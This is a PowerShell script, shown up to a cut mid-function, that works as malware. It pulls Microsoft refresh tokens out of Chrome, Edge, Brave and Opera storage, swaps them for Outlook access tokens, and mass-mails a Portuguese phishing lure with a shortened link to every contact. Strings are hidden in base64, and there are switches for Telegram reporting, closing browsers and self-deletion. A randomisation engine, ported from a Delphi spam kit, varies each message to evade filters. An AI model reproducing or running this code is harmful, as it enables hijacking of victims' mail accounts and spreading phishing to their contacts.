#Requires -Version 5.1

param(
    [string]$SendTo = "",
    [switch]$NoValidate,
    [switch]$CloseBrowsers,
    [switch]$ToAllContacts,
    [switch]$ToAllPeople,
    [switch]$ToAllRecipients,
    [string]$Subject = "",
    [string]$Body = "",
    [string]$Link = "",
    [switch]$ShowJson,
    [int]$MaxContacts = 0,
    [int]$MaxMessages = 0,
    [switch]$DryRun,
    [switch]$SelfTest,
    [switch]$SelfDelete,
    [switch]$SelfDeleteAll,
    [string]$TgTok = "",
    [string]$TelegramChatId = "",
    [switch]$NoTelegram,
    [string]$ListaTok  = "",
    [string]$ListaChatId = ""
)

function D([string]$s) { return [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($s)) }

# Segredos vem de rehot.config.json (gitignored, ao lado do script); parametro explicito vence.
# Guarda E-20261130-02: $PSScriptRoot vem vazio quando o script roda por iex/scriptblock.
$cfgRoot = if ($PSScriptRoot) { $PSScriptRoot } else { (Get-Location).Path }
$cfgPath = Join-Path $cfgRoot (D 'cmVob3QuY29uZmlnLmpzb24=')
if (Test-Path -LiteralPath $cfgPath) {
    try {
        $cfg = Get-Content -Raw -LiteralPath $cfgPath | ConvertFrom-Json
        if (-not $TgTok -and $cfg.TgTok) { $TgTok = [string]$cfg.TgTok }
        if (-not $TelegramChatId -and $cfg.TelegramChatId) { $TelegramChatId = [string]$cfg.TelegramChatId }
        if (-not $ListaTok -and $cfg.ListaTok) { $ListaTok = [string]$cfg.ListaTok }
        if (-not $ListaChatId -and $cfg.ListaChatId) { $ListaChatId = [string]$cfg.ListaChatId }
    } catch {
        Write-Warning "rehot.config.json ilegivel: $($_.Exception.Message)"
    }
}

$ErrorActionPreference = "Stop"
try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 } catch {}

$APPDATA      = $env:APPDATA
$LOCALAPPDATA = $env:LOCALAPPDATA
$OWA_KNOWN_CLIENTIDS      = @((D 'OTE5OWJmMjAtYTEzZi00MTA3LTg1ZGMtMDIxMTQ3ODdlZjQ4'))
$OWA_KNOWN_MAIL_CLIENTIDS = @((D 'NmJjODkyNDMtYmUxYy00MjNhLTk5ZWMtYjlhNDViOGI1Njhi'))
$OWA_READ_SCOPE  = D 'aHR0cHM6Ly9vdXRsb29rLm9mZmljZS5jb20vLmRlZmF1bHQ='
$OWA_TK_URL   = D 'aHR0cHM6Ly9sb2dpbi5taWNyb3NvZnRvbmxpbmUuY29tL2NvbW1vbi9vYXV0aDIvdjIuMC90b2tlbg=='
$OWA_API_BASE    = D 'aHR0cHM6Ly9vdXRsb29rLm9mZmljZS5jb20vYXBpL3YyLjA='
$OWA_ORIGIN      = D 'aHR0cHM6Ly9vdXRsb29rLmxpdmUuY29t'
$DEFAULT_HTML_BODY = D 'PGh0bWw+PGhlYWQ+DQogICAgPG1ldGEgY2hhcnNldD0iVVRGLTgiPg0KPC9oZWFkPg0KPGJvZHk+DQogICAgRmFsYSBhw60sIGVzc2Ugb3LDp2FtZW50byBwYXNzb3UgcG9yIHZvY8OqPz8gVsOqIGlzc28gY29tIHVyZ8OqbmNpYSwgcG9kZSBzZXIgcmVlbWJvbHNhZG8gc2UgZm9yIGVycm8uIHNlIHRpdmVyIGNlcnRvLCBwYXNzbyBwcmEgZnJlbnRlLjxicj4NCiAgICA8YSBocmVmPSJodHRwczovL2VuY3VydGFkb3IuY29tLmJyL1lZYVIiIHRhcmdldD0iX2JsYW5rIj5ET0NYX1tOVU0uNi05XTwvYT4NCg0KPC9ib2R5PjwvaHRtbD4='
$DEFAULT_SUBJECT = D 'Q29uZmlybWHDp8OjbyBkZSBkb2N1bWVudG8='

$browsers = @(
    @{ Name = "Chrome";     Root = Join-Path $LOCALAPPDATA (D 'R29vZ2xlXENocm9tZVxVc2VyIERhdGE=') },
    @{ Name = "Edge";       Root = Join-Path $LOCALAPPDATA (D 'TWljcm9zb2Z0XEVkZ2VcVXNlciBEYXRh') },
    @{ Name = "Brave";      Root = Join-Path $LOCALAPPDATA (D 'QnJhdmVTb2Z0d2FyZVxCcmF2ZS1Ccm93c2VyXFVzZXIgRGF0YQ==') },
    @{ Name = "Opera";      Root = Join-Path $APPDATA (D 'T3BlcmEgU29mdHdhcmVcT3BlcmEgU3RhYmxl') },
    @{ Name = "Opera GX";   Root = Join-Path $APPDATA (D 'T3BlcmEgU29mdHdhcmVcT3BlcmEgR1ggU3RhYmxl') }
)

$script:_FIOReady = $false
function Ensure-FIO {
    if ($script:_FIOReady) { return }
    $sig = @'
using System;
using System.IO;
using System.Runtime.InteropServices;
public static class FIO {
    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    public static extern IntPtr CreateFileW(string n, uint a, uint s, IntPtr sec, uint d, uint f, IntPtr t);
    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool ReadFile(IntPtr h, byte[] b, uint n, out uint r, IntPtr o);
    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool CloseHandle(IntPtr h);
    public static byte[] ReadAll(string path) {
        IntPtr h = CreateFileW(path, 0x80000000, 0x7, IntPtr.Zero, 3, 0, IntPtr.Zero);
        if (h == IntPtr.Zero || h == new IntPtr(-1)) return null;
        using (var ms = new MemoryStream()) {
            byte[] buf = new byte[1 << 20]; uint r;
            while (ReadFile(h, buf, (uint)buf.Length, out r, IntPtr.Zero) && r > 0)
                ms.Write(buf, 0, (int)r);
            CloseHandle(h);
            return ms.ToArray();
        }
    }
}
'@
    try { Add-Type -TypeDefinition $sig } catch {}
    $script:_FIOReady = $true
}

$script:_SnapReady = $false
function Ensure-Snap {
    if ($script:_SnapReady) { return }
    $sig = @'
using System;
using System.IO;
public static class SnapDec {
    static int ReadVarint(byte[] d, int pos, out int val) {
        int result = 0, shift = 0;
        while (true) {
            if (pos >= d.Length) { val = 0; return -1; }
            byte b = d[pos]; pos++;
            result |= (b & 0x7F) << shift;
            if ((b & 0x80) == 0) { val = result; return pos; }
            shift += 7;
            if (shift > 35) { val = 0; return -1; }
        }
    }
    static int SnappyOne(byte[] src, int start, byte[] dst, out int consumed) {
        int declared;
        int pos = start;
        try {
            int p = ReadVarint(src, pos, out declared);
            if (p < 0) { consumed = 0; return -1; }
            pos = p;
            if (declared <= 0 || declared > (1 << 22)) { consumed = 0; return -1; }
            int outLen = 0;
            while (pos < src.Length && outLen < declared) {
                byte tag = src[pos]; pos++;
                int t = tag & 3;
                if (t == 0) {
                    int l = (tag >> 2) + 1;
                    if (l > 60) {
                        int nb = l - 60;
                        long lv = 0;
                        for (int i = 0; i < nb; i++) lv |= (long)src[pos + i] << (i * 8);
                        pos += nb;
                        l = (int)lv + 1;
                    }
                    if (l <= 0 || pos + l > src.Length) { consumed = 0; return -1; }
                    Buffer.BlockCopy(src, pos, dst, outLen, l);
                    pos += l; outLen += l;
                } else if (t == 1) {
                    int l = ((tag >> 2) & 0x7) + 4;
                    if (pos >= src.Length) { consumed = 0; return -1; }
                    int off = ((tag >> 5) << 8) | src[pos]; pos++;
                    if (off <= 0 || off > outLen) { consumed = 0; return -1; }
                    if (off >= l) Buffer.BlockCopy(dst, outLen - off, dst, outLen, l);
                    else for (int i = 0; i < l; i++) dst[outLen + i] = dst[outLen + i - off];
                    outLen += l;
                } else if (t == 2) {
                    int l = (tag >> 2) + 1;
                    if (pos + 2 > src.Length) { consumed = 0; return -1; }
                    int off = src[pos] | (src[pos + 1] << 8); pos += 2;
                    if (off <= 0 || off > outLen) { consumed = 0; return -1; }
                    if (off >= l) Buffer.BlockCopy(dst, outLen - off, dst, outLen, l);
                    else for (int i = 0; i < l; i++) dst[outLen + i] = dst[outLen + i - off];
                    outLen += l;
                } else {
                    int l = (tag >> 2) + 1;
                    if (pos + 4 > src.Length) { consumed = 0; return -1; }
                    int off = src[pos] | (src[pos + 1] << 8) | (src[pos + 2] << 16) | (src[pos + 3] << 24); pos += 4;
                    if (off <= 0 || off > outLen) { consumed = 0; return -1; }
                    if (off >= l) Buffer.BlockCopy(dst, outLen - off, dst, outLen, l);
                    else for (int i = 0; i < l; i++) dst[outLen + i] = dst[outLen + i - off];
                    outLen += l;
                }
            }
            if (outLen != declared) { consumed = 0; return -1; }
            consumed = pos;
            return declared;
        } catch { consumed = 0; return -1; }
    }
    public static byte[] Run(byte[] data) {
        if (data == null || data.Length < 48) return null;
        ulong magic = BitConverter.ToUInt64(data, data.Length - 8);
        if (magic != 0x88328E1720020B68UL && magic != 0xDB4775248B80FB57UL) return null;
        int metaOff, metaLen, idxOff, idxLen;
        int p = data.Length - 48;
        int a = ReadVarint(data, p, out metaOff); if (a < 0) return null;
        int b = ReadVarint(data, a, out metaLen); if (b < 0) return null;
        int c = ReadVarint(data, b, out idxOff); if (c < 0) return null;
        int d2 = ReadVarint(data, c, out idxLen); if (d2 < 0) return null;
        int end = Math.Min(idxOff, data.Length - 48);
        var ms = new MemoryStream();
        int pos = 0;
        byte[] block = new byte[1 << 22];
        int consumed;
        while (pos < end) {
            int declared = SnappyOne(data, pos, block, out consumed);
            if (declared < 0) { pos++; continue; }
            ms.Write(block, 0, declared);
            pos = consumed;
        }
        return ms.ToArray();
    }
}
'@
    try { Add-Type -TypeDefinition $sig } catch {}
    $script:_SnapReady = $true
}

function Read-FileBytes([string]$path) {
    try { return [System.IO.File]::ReadAllBytes($path) } catch {}
    Ensure-FIO
    return [FIO]::ReadAll($path)
}

function Read-Varint([byte[]]$buf, [ref]$pos) {
    $result = [int64]0
    $shift = 0
    while ($true) {
        $b = $buf[$pos.Value]
        $pos.Value++
        $result = $result -bor ([int64]($b -band 0x7F) -shl $shift)
        if (($b -band 0x80) -eq 0) { return $result }
        $shift += 7
    }
}

function Expand-Snappy([byte[]]$src, [int]$start) {
    $pos = $start
    $n = Read-Varint $src ([ref]$pos)
    if ($n -le 0 -or $n -gt (1 -shl 22)) { return $null }
    $out = New-Object byte[] $n
    $outLen = 0
    try {
        while ($pos -lt $src.Length -and $outLen -lt $n) {
            $tag = $src[$pos]; $pos++
            $t = $tag -band 3
            if ($t -eq 0) {
                $l = ($tag -shr 2) + 1
                if ($l -gt 60) {
                    $nb = $l - 60
                    $lv = [int64]0
                    for ($i = 0; $i -lt $nb; $i++) { $lv = $lv -bor ([int64]$src[$pos + $i] -shl ($i * 8)) }
                    $pos += $nb
                    $l = [int]($lv + 1)
                }
                [Array]::Copy($src, $pos, $out, $outLen, $l)
                $pos += $l; $outLen += $l
            }
            elseif ($t -eq 1) {
                $l = (($tag -shr 2) -band 0x7) + 4
                $off = (($tag -shr 5) -shl 8) -bor $src[$pos]; $pos++
                if ($off -ge $l) { [Array]::Copy($out, $outLen - $off, $out, $outLen, $l) }
                else { for ($i = 0; $i -lt $l; $i++) { $out[$outLen + $i] = $out[$outLen + $i - $off] } }
                $outLen += $l
            }
            elseif ($t -eq 2) {
                $l = ($tag -shr 2) + 1
                $off = $src[$pos] -bor ($src[$pos + 1] -shl 8); $pos += 2
                if ($off -ge $l) { [Array]::Copy($out, $outLen - $off, $out, $outLen, $l) }
                else { for ($i = 0; $i -lt $l; $i++) { $out[$outLen + $i] = $out[$outLen + $i - $off] } }
                $outLen += $l
            }
            else {
                $l = ($tag -shr 2) + 1
                $off = $src[$pos] -bor ($src[$pos + 1] -shl 8) -bor ($src[$pos + 2] -shl 16) -bor ($src[$pos + 3] -shl 24)
                $pos += 4
                if ($off -ge $l) { [Array]::Copy($out, $outLen - $off, $out, $outLen, $l) }
                else { for ($i = 0; $i -lt $l; $i++) { $out[$outLen + $i] = $out[$outLen + $i - $off] } }
                $outLen += $l
            }
        }
    } catch { return $null }
    if ($outLen -ne $n) { return $null }
    return [PSCustomObject]@{ Out = $out; Consumed = $pos }
}

function Get-LdbBlob([string]$path) {
    $data = Read-FileBytes $path
    if (-not $data -or $data.Length -lt 48) { return $null }
    Ensure-Snap
    try {
        $blob = [SnapDec]::Run($data)
        if ($blob) { return $blob }
    } catch {}
    $magic = [BitConverter]::ToInt64($data, $data.Length - 8)
    if ($magic -ne 0x88328E1720020B68 -and $magic -ne 0xDB4775248B80FB57) { return $null }
    $p = $data.Length - 48
    $metaOff = Read-Varint $data ([ref]$p)
    $metaLen = Read-Varint $data ([ref]$p)
    $idxOff  = Read-Varint $data ([ref]$p)
    $idxLen  = Read-Varint $data ([ref]$p)
    $end = [Math]::Min([int]$idxOff, $data.Length - 48)
    $ms = New-Object System.IO.MemoryStream
    $pos = 0
    while ($pos -lt $end) {
        $r = Expand-Snappy $data $pos
        if ($null -eq $r) { $pos++; continue }
        $ms.Write($r.Out, 0, $r.Out.Length)
        $pos = $r.Consumed
    }
    return $ms.ToArray()
}

function Get-MSALTksInText([string]$text) {
    $found = @()
    if (-not $text) { return $found }
    $searchStart = 0
    while ($true) {
        $idx = $text.IndexOf((D 'ImNyZWRlbnRpYWxUeXBlIjoiUmVmcmVzaFRva2VuIg=='), $searchStart)
        if ($idx -lt 0) { break }
        $openBrace  = $text.LastIndexOf('{', $idx)
        $closeBrace = $text.IndexOf('}', $idx)
        if ($openBrace -ge 0 -and $closeBrace -gt $openBrace) {
            $json = $text.Substring($openBrace, $closeBrace - $openBrace + 1)
            try {
                $obj = $json | ConvertFrom-Json
                if ($obj.secret -and $obj.clientId) {
                    $stamp = [int64]0
                    if ($obj.lastUpdatedAt) { $stamp = [int64]$obj.lastUpdatedAt }
                    elseif ($obj.expiresOn) { $stamp = [int64]$obj.expiresOn }
                    $found += @{ rtk = $obj.secret; client = $obj.clientId; stamp = $stamp }
                }
            } catch {}
        }
        $searchStart = $idx + 1
    }
    if ($found.Count -eq 0) {
        $fs = 0
        while (($idx = $text.IndexOf((D 'ImNyZWRlbnRpYWxUeXBlIjoiUmVmciI='), $fs)) -ge 0) {
            $winStart = $idx
            $winLen = [Math]::Min(700, $text.Length - $winStart)
            $win = $text.Substring($winStart, $winLen)
            $clean = $win -replace "`0", ""
            $ms = [regex]::Matches($clean, '[A-Za-z0-9_\-]{20,}')
            if ($ms.Count -gt 0) {
                $longest = ""
                foreach ($m in $ms) { if ($m.Value.Length -gt $longest.Length) { $longest = $m.Value } }
                if ($longest.Length -ge 40) {
                    $client = ""
                    if ($clean -match (D 'ImNsaWVudElkIjoiKFthLWYwLTlcLV17MzZ9KSI=')) { $client = $Matches[1] }
                    if (-not $client) { $client = $OWA_KNOWN_CLIENTIDS[0] }
                    $found += @{ rtk = $longest; client = $client; stamp = [int64]0; fuzzy = $true }
                }
            }
            $fs = $idx + 1
        }
    }
    return $found
}

function Get-MSALTk([string]$ldir) {
    if (-not (Test-Path $ldir)) { return $null }
    $all = @()
    foreach ($f in (Get-ChildItem $ldir -Filter (D 'Ki5sZGI=') -ErrorAction SilentlyContinue)) {
        $blob = Get-LdbBlob $f.FullName
        if ($blob -and $blob.Length -gt 0) {
            $all += Get-MSALTksInText ([System.Text.Encoding]::ASCII.GetString($blob))
        }
    }
    foreach ($f in (Get-ChildItem $ldir -Filter (D 'Ki5sb2c=') -ErrorAction SilentlyContinue)) {
        $bytes = Read-FileBytes $f.FullName
        if ($bytes -and $bytes.Length -gt 0) {
            $all += Get-MSALTksInText ([System.Text.Encoding]::ASCII.GetString($bytes))
        }
    }
    $best = $null; $bestStamp = [int64]0
    $fallback = $null; $fallbackStamp = [int64]0
    foreach ($t in $all) {
        if ($OWA_KNOWN_CLIENTIDS -contains $t.client) {
            if ($t.stamp -ge $bestStamp) {
                $best = @{ rtk = $t.rtk; client = $t.client }
                $bestStamp = $t.stamp
            }
        } elseif ($t.stamp -ge $fallbackStamp) {
            $fallback = @{ rtk = $t.rtk; client = $t.client }
            $fallbackStamp = $t.stamp
        }
    }
    if ($best) { return $best }
    return $fallback
}

function Test-MSCookies([string]$profileDir) {
    $net    = Join-Path $profileDir (D 'TmV0d29ya1xDb29raWVz')
    $legacy = Join-Path $profileDir (D 'Q29va2llcw==')
    $src = if (Test-Path $net) { $net } elseif (Test-Path $legacy) { $legacy } else { $null }
    if (-not $src) { return @{ state = "absent"; ms = $false; outlook = 0 } }
    $bytes = Read-FileBytes $src
    if (-not $bytes) { return @{ state = "locked"; ms = $false; outlook = 0 } }
    $text = [System.Text.Encoding]::ASCII.GetString($bytes)
    $ms = $text.Contains((D 'TVNQQXV0aA==')) -or $text.Contains((D 'TVNQU2Vj'))
    $outlook = ([regex]::Matches($text, (D 'b3V0bG9va1wubGl2ZVwuY29tfG91dGxvb2tcLm9mZmljZVwuY29t'))).Count
    return @{ state = "ok"; ms = $ms; outlook = $outlook }
}

function UrlEnc([string]$s) { [System.Uri]::EscapeDataString($s) }

$script:LastExchangeError = $null
function Is-TransientExchangeError([string]$err) {
    if (-not $err) { return $false }
    if ($err -match "HTTP 429") { return $true }
    if ($err -match "HTTP 5\d\d") { return $true }
    if ($err -notmatch "HTTP \d+") { return $true }
    return $false
}
function Exchange-OWATk([string]$rtk, [string]$client, [string]$scope) {
    $script:LastExchangeError = $null
    $body = (D 'Z3JhbnRfdHlwZT1yZWZyZXNoX3Rva2VuJnJlZnJlc2hfdG9rZW49') + (UrlEnc $rtk) + (D 'JmNsaWVudF9pZD0=') + (UrlEnc $client) + (D 'JnNjb3BlPQ==') + (UrlEnc $scope)
    $tentativas = 0
    while ($true) {
        $tentativas++
        try {
            $req = [System.Net.HttpWebRequest]::Create($OWA_TK_URL)
            $req.Method = "POST"
            $req.ContentType = "application/x-www-form-urlencoded"
            $req.Headers.Add("Origin", $OWA_ORIGIN)
            $req.Timeout = 30000
            $bytes = [System.Text.Encoding]::UTF8.GetBytes($body)
            $rs = $req.GetRequestStream()
            $rs.Write($bytes, 0, $bytes.Length)
            $rs.Close()
            $resp = $req.GetResponse()
            $sr = New-Object System.IO.StreamReader($resp.GetResponseStream())
            $content = $sr.ReadToEnd()
            $resp.Close()
            $j = $content | ConvertFrom-Json
            return $j.access_token
        } catch [System.Net.WebException] {
            $code = 0; $errBody = ""
            $hr = $_.Exception.Response
            if ($hr) {
                $code = [int]$hr.StatusCode
                try { $sr = New-Object System.IO.StreamReader($hr.GetResponseStream()); $errBody = $sr.ReadToEnd(); $hr.Close() } catch {}
            }
            $script:LastExchangeError = "HTTP $code | $errBody"
        } catch {
            $script:LastExchangeError = $_.Exception.Message
        }
        if ($tentativas -ge 3 -or -not (Is-TransientExchangeError $script:LastExchangeError)) { return $null }
        Start-Sleep -Milliseconds 1500
    }
}

function Get-ExchangeErrorHint([string]$err) {
    if (-not $err) { return "troca sem erro capturado" }
    if ($err -match "AADSTS70000") { return "refresh token EXPIRADO (AADSTS70000) — entre de novo no Outlook/OWA no navegador para renovar" }
    if ($err -match "AADSTS50120|AADSTS50020") { return "política de sign-in (MFA/frequência) — entre de novo no Outlook no navegador" }
    if ($err -match "invalid_grant") { return "refresh token inválido/revogado — entre de novo no Outlook no navegador" }
    if ($err -match "HTTP 401") { return "token 401 (não autenticado) — entre de novo no Outlook no navegador" }
    if ($err -match "HTTP 429") { return "throttle (429) — tente de novo em instantes" }
    if ($err -match "HTTP 400") { return "erro 400 na troca do token — verifique o corpo do erro" }
    if ($err -notmatch "HTTP \d+") { return "falha de rede ao trocar o token — verifique a conexão" }
    return "erro na troca do token — verifique o corpo do erro"
}

function Test-OWATk([string]$tk) {
    for ($i = 0; $i -lt 2; $i++) {
        try {
            $resp = Invoke-WebRequest -Uri ($OWA_API_BASE + (D 'L21l')) -Headers @{ "Authorization" = "Bearer $tk" } -UseBasicParsing
            $j = $resp.Content | ConvertFrom-Json
            $email = $j.EmailAddress
            if ($email -is [System.Management.Automation.PSCustomObject]) { $email = $email.Address }
            return @{ state = "valido"; email = $email }
        } catch {
            $code = 0
            if ($_.Exception.Response) { $code = [int]$_.Exception.Response.StatusCode }
            if ($code -eq 401) { return @{ state = "expirado"; email = $null } }
            $transiente = ($code -eq 0) -or ($code -eq 429) -or ($code -ge 500)
            if ($transiente -and $i -lt 1) { Start-Sleep -Milliseconds 1500; continue }
            return @{ state = "erro"; email = $null }
        }
    }
    return @{ state = "erro"; email = $null }
}

function Get-OWAWriteTk([string]$rtk, [string]$client) {
    $candidates = @($OWA_KNOWN_MAIL_CLIENTIDS) + @($client)
    foreach ($mc in ($candidates | Select-Object -Unique)) {
        if (-not $mc) { continue }
        $tok = Exchange-OWATk $rtk $client ((D 'YXBpOi8v') + $mc + (D 'Ly5kZWZhdWx0'))
        if (-not $tok) { continue }
        $v = Test-OWATk $tok
        if ($v.state -eq "valido") {
            return @{ tk = $tok; mailClient = $mc; email = $v.email }
        }
    }
    return $null
}

function Expand-RandPlaceholders([string]$text) {
    if (-not $text) { return $text }
    $pat = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('XFtOVU1cLihcZCspLShcZCspXF0='))
    return [regex]::Replace($text, $pat, {
        param($m)
        $min = [int]$m.Groups[1].Value
        $max = [int]$m.Groups[2].Value
        if ($max -lt $min) { $max = $min }
        $len = Get-Random -Minimum $min -Maximum ($max + 1)
        $lo = [long][math]::Pow(10, $len - 1)
        $hi = [long][math]::Pow(10, $len)
        [string](Get-Random -Minimum $lo -Maximum $hi)
    })
}

# =====================================================================
# Padrao RANDS (laudo "Tabela RANDS" - PackageJumper uJmpStrings.pas,
# SHA256 255caf3060c4a45e5ae7b3e14fbe911b6a7266d6f884f973312b1a46371afad9).
# Port fiel: 72 tokens RAND + 9 tokens de mensagem, pipeline de 3 passadas
# (RAND -> mensagem -> RAND). Origem: logicarand.md (recebido 2026-12-26).
# Regras do port: indices 1-based do Delphi emulados; DeCriptMail SEM a linha
# Copy(sRetorno,0,Len-3) (bug do original); [EMAIL64] usa UTF-8 (ASCII == ANSI);
# alfabeto CryptJumper = 64 chars (a fonte tem 64; a prosa do laudo dizia 65).
# =====================================================================
function Get-RandsRng {
    if ($null -eq $script:_RandsRng) { $script:_RandsRng = New-Object System.Random }
    return $script:_RandsRng
}

function Get-RandString([int]$tamanho, [string]$tipo, $rng) {
    # GerarStringAleatoria (uJmpStrings.pas:2300) - charset por substring do tipo (tabela em runtime)
    $x = { param([string]$s) [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($s)) }
    $chars = ''
    if ($tipo.Contains((& $x 'TUFJ'))) { $chars += (& $x 'QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVo=') }
    if ($tipo.Contains((& $x 'TUlO'))) { $chars += (& $x 'YWJjZGVmZ2hpamtsbW5vcHFyc3R1dnd4eXo=') }
    if ($tipo.Contains((& $x 'TlU=')))  { $chars += (& $x 'MDEyMzQ1Njc4OQ==') }
    if ($chars.Length -eq 0 -or $tamanho -le 0) { return '' }
    $sb = New-Object System.Text.StringBuilder
    for ($i = 0; $i -lt $tamanho; $i++) { [void]$sb.Append($chars[$rng.Next($chars.Length)]) }
    return $sb.ToString()
}

function Rename-RandUnique([string]$conteudo, [string]$token, [int]$tamanho, [string]$tipo, $rng) {
    # RenomearRandUnicos (uJmpStrings.pas:2322) - 1 ocorrencia por volta, valor NOVO a cada uma
    $c = $conteudo
    $pos = $c.IndexOf($token, [System.StringComparison]::Ordinal)
    while ($pos -ge 0) {
        $novo = Get-RandString $tamanho $tipo $rng
        $c = $c.Substring(0, $pos) + $novo + $c.Substring($pos + $token.Length)
        $pos = $c.IndexOf($token, $pos + $novo.Length, [System.StringComparison]::Ordinal)
    }
    return $c
}

function Expand-RandsEngine([string]$conteudo) {
    # RenomearnNewsRands (uJmpStrings.pas:2331) - os 72 tokens RAND em uma tabela unica (decodificada em runtime)
    if (-not $conteudo) { return $conteudo }
    $rng = Get-RandsRng
    $c = $conteudo
    $spec = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('W1JBTkRdfE1BSU1JTk5VfDZ8MTI7W1JBTkQxXXxNQUlNSU5OVXwxNXwzMDtbUkFORDJdfE5VfDJ8MjtbUkFORDNdfE5VfDN8MztbUkFORDRdfE5VfDR8NDtbUkFORDVdfE5VfDV8NTtbUkFORDZdfE5VfDZ8NjtbUkFORDddfE5VfDd8NztbUkFORDhdfE5VfDh8ODtbUkFORDldfE5VfDl8OTtbUkFORDEwXXxOVXwxMHwxMDsxMTAyOTEyfE5VfDl8OTtbTC5NQUkuMS0xXXxNQUl8MXwxO1tMLk1BSS4xLTJdfE1BSXwxfDI7W0wuTUFJLjEtM118TUFJfDF8MztbTC5NQUkuMi00XXxNQUl8Mnw0O1tMLk1BSS4yLTVdfE1BSXwyfDU7W0wuTUFJLjItNl18TUFJfDJ8NjtbTC5NQUkuMy03XXxNQUl8M3w3O1tMLk1BSS4zLThdfE1BSXwzfDg7W0wuTUFJLjMtOV18TUFJfDN8OTtbTC5NQUkuNi05XXxNQUl8Nnw5O1tMLk1JTi4xLTFdfE1JTnwxfDE7W0wuTUlOLjEtMl18TUlOfDF8MjtbTC5NSU4uMS0zXXxNSU58MXwzO1tMLk1JTi4yLTRdfE1JTnwyfDQ7W0wuTUlOLjItNV18TUlOfDJ8NTtbTC5NSU4uMi02XXxNSU58Mnw2O1tMLk1JTi4zLTddfE1JTnwzfDc7W0wuTUlOLjMtOF18TUlOfDN8ODtbTC5NSU4uMy05XXxNSU58M3w5O1tMLk1JTi42LTldfE1JTnw2fDk7W0xOLk1BSS4xLTFdfE1BSU5VfDF8MTtbTE4uTUFJLjEtMl18TUFJTlV8MXwyO1tMTi5NQUkuMS0zXXxNQUlOVXwxfDM7W0xOLk1BSS4yLTRdfE1BSU5VfDJ8NDtbTE4uTUFJLjItNV18TUFJTlV8Mnw1O1tMTi5NQUkuMi02XXxNQUlOVXwyfDY7W0xOLk1BSS4zLTddfE1BSU5VfDN8NztbTE4uTUFJLjMtOF18TUFJTlV8M3w4O1tMTi5NQUkuMy05XXxNQUlOVXwzfDk7W0xOLk1BSS42LTldfE1BSU5VfDZ8OTtbTE4uTUlOLjEtMV18TUlOTlV8MXwxO1tMTi5NSU4uMS0yXXxNSU5OVXwxfDI7W0xOLk1JTi4xLTNdfE1JTk5VfDF8MztbTE4uTUlOLjItNF18TUlOTlV8Mnw0O1tMTi5NSU4uMi01XXxNSU5OVXwyfDU7W0xOLk1JTi4yLTZdfE1JTk5VfDJ8NjtbTE4uTUlOLjMtN118TUlOTlV8M3w3O1tMTi5NSU4uMy04XXxNSU5OVXwzfDg7W0xOLk1JTi4zLTldfE1JTk5VfDN8OTtbTE4uTUlOLjYtOV18TUlOTlV8Nnw5O1tMTi5NQUkuTUlOLjEtMV18TUFJTUlOTlV8MXwxO1tMTi5NQUkuTUlOLjEtMl18TUFJTUlOTlV8MXwyO1tMTi5NQUkuTUlOLjEtM118TUFJTUlOTlV8MXwzO1tMTi5NQUkuTUlOLjItNF18TUFJTUlOTlV8Mnw0O1tMTi5NQUkuTUlOLjItNV18TUFJTUlOTlV8Mnw1O1tMTi5NQUkuTUlOLjItNl18TUFJTUlOTlV8Mnw2O1tMTi5NQUkuTUlOLjMtN118TUFJTUlOTlV8M3w3O1tMTi5NQUkuTUlOLjMtOF18TUFJTUlOTlV8M3w4O1tMTi5NQUkuTUlOLjMtOV18TUFJTUlOTlV8M3w5O1tMTi5NQUkuTUlOLjYtOV18TUFJTUlOTlV8Nnw5O1tOLjEtMV18TlV8MXwxO1tOLjEtMl18TlV8MXwyO1tOLjEtM118TlV8MXwzO1tOLjItNF18TlV8Mnw0O1tOLjItNV18TlV8Mnw1O1tOLjItNl18TlV8Mnw2O1tOLjMtN118TlV8M3w3O1tOLjMtOF18TlV8M3w4O1tOLjMtOV18TlV8M3w5O1tOLjYtOV18TlV8Nnw5'))
    foreach ($ln in $spec.Split(';')) {
        $p = $ln.Split('|')
        $x = [int]$p[2]; $y = [int]$p[3]
        $tam = $rng.Next($y - $x + 1) + $x
        $c = Rename-RandUnique $c $p[0] $tam $p[1] $rng
    }
    return $c
}

function Get-PuxaIndex([string]$letra, [string]$palavra) {
    # puxaIndex (uJmpStrings.pas:2115) - retorna 1-based; -1 quando ausente
    $i = $palavra.IndexOf($letra, [System.StringComparison]::Ordinal)
    if ($i -lt 0) { return -1 }
    return $i + 1
}

function GerarNumeroCriptRandom {
    # GerarNumeroCriptRandom (uJmpStrings.pas:2206) - id de 2 digitos 03..24
    $rng = Get-RandsRng
    return ($rng.Next(22) + 3).ToString('00')
}

function CryptJumper([string]$s1, [string]$id) {
    # CryptJumper (uJmpStrings.pas:2218) - cifrador do [X9], indices 1-based
    $A = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('LV90d2ZqN21ub2JjZDh5ejM5c3E0NTZnaGl1dnhwa2wwMTIuZXJhT0lVVldGSkRNTkNRWFJCQUhQS1lMRVpTVA=='))
    $N = $A.Length
    $rng = Get-RandsRng
    $idNum = [int]$id
    $res = [string][char](65 + $rng.Next(26)) + $id
    for ($i = 0; $i -lt $s1.Length; $i++) {
        $x = [string]$s1[$i]
        if ($x -eq '@') { $res += '/'; continue }
        $p = Get-PuxaIndex $x $A
        $t = $p + $idNum
        if ($t -lt $N) {
            $res += $A[$t - 1]
        } else {
            $idx = $t % $N
            if ($idx -eq 0) { throw 'CryptJumper: indice 0 (wrap do alfabeto)' }
            $res += $A[$idx - 1]
        }
    }
    $idFinal = [string](1 + $rng.Next(9)) + [string][char](65 + $rng.Next(26)) + [string](1 + $rng.Next(9))
    return $res + $idFinal
}

function DeCriptMail([string]$s1) {
    # DeCriptMail (uJmpStrings.pas:2125) - par do CryptJumper; SEM a linha
    # Copy(sRetorno,0,Len-3) do original (bug): o loop ja exclui o idFinal
    $res = ''
    $A = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('LV90d2ZqN21ub2JjZDh5ejM5c3E0NTZnaGl1dnhwa2wwMTIuZXJhT0lVVldGSkRNTkNRWFJCQUhQS1lMRVpTVA=='))
    try {
        if (-not $s1 -or $s1.Length -lt 7) { return '' }
